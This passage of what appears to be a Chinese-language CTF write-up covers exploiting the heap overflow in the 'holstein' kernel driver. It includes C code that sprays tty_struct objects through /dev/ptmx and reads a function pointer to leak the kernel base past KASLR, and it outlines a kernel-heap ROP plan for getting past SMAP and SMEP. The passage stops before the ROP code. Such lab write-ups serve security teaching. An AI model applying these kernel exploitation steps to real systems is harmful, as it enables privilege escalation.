随后花了1个多小时研究为什么改init，关闭kptr_restrict和改sh的uid为0报错，前者修改后报错没这个文件，后者改完直接sys目录就mount不上了。结果发现tmd init居然不在init里，在这里

![image-20241027153418705](./images/24.webp)

然后修改这里成功了。很难绷的住。

### 分析

open kmalloc了0x400 byte的内存给全局变量g_buf，read和write都给了几乎任意size的读取和写入。

![image-20241027123426345](./images/25.webp)

kaslr和smep，smap都开启。首先，因为分配的是0x400 size的内存，也就是1024，所以slub会在kmalloc-1024区域分配。我们这里漏洞原语是堆溢出，可以溢出到g_buf的后面的对象中。但是后面的对象未知，也不好直接利用。这里需要通过堆喷射的方法，将我们想要攻击的结构体喷射到这个存在堆溢出漏洞的g_buf的周围，从而让其溢出后可以攻击到我们想要它攻击的对象。

喷射需要喷射同样在kmalloc-1024区域分配的结构体，这里使用经典的tty_struct结构体。open(“/dev/ptmx”)即刻alloc 一个tty_struct结构体对象。用测试代码测试堆喷射和堆溢出是否成功。

```c++
int main() {
  int spray[100];
  for (int i = 0; i < 50; i++) {
    spray[i] = open("/dev/ptmx", O_RDONLY | O_NOCTTY);
  }

  int fd = open("/dev/holstein", O_RDWR);

  for (int i = 50; i < 100; i++) {
    spray[i] = open("/dev/ptmx", O_RDONLY | O_NOCTTY);
  }

  char buf[0x500];
  memset(buf, 'A', 0x500);
  write(fd, buf, 0x500);

  getchar();

  close(fd);
  return 0;
}
```

打包后在write处下断

可以看到，没write之前的结构

![image-20241027154804950](./images/26.webp)

+0x800的位置没喷到tty_struct，不过没关系了。我们只要能溢出后面第一个就够了。执行玩copy_from_user后再次查看堆布局

![image-20241027154915012](./images/27.webp)

可以看到tty_struct刚开始的部分已经被我们的输入覆盖了。这意味着我们可以成功的通过堆溢出控制tty_struct结构体了。

随后逐个攻破各个保护

#### kaslr

内核基地址随机化，我们首先需要找到放置在内核地址上的函数指针，因为它们的相对偏移是不变的，我们如果能获取一个内核函数指针，减去偏移就可以获得内核基地址，从而绕过kaslr。

易知tty_struct的ops就是内核的函数指针。偏移是0x18，我们只需要在喷射后的tty_struct结构体的偏移0x18读出来，减去相对偏移即刻获取内核基地址。

![image-20241027160754295](./images/28.webp)

内核基地址用cat /proc/kallsyms | grep _text可以获取。相减得到差值0xc38880

随后调用read，查看在偏移多少的位置是ops的地址，如何减去偏移即可获取基地址

![image-20241027163926087](./images/29.png)

![image-20241027163934490](./images/30.webp)

131*8 = 1048 = 0x418

```c++
char buf[0x730];
ssize_t read_size = read(fd, buf, 0x730);
size_t kernel_base = *(size_t *)(&buf[0x418]) - 0xc38880;
```

#### smap和smep

因为同时开启smap和smep，我们首先没法在用户态构造好伪造的函数表后，用operation的ops表**指向它**(SMAP拦下,因为内核无法访问用户态空间)然后去**用户态执行**(smep拦下，内核无法在用户态执行代码)。这里我们采用的办法是在内核堆(g_buf)上构造函数表，然后去内核堆上执行我们的rop链。

首先测试一下，当我们用ioctl触发ptmx的tty_struct结构体时，我们执行的是其ops中的哪个位置的函数。
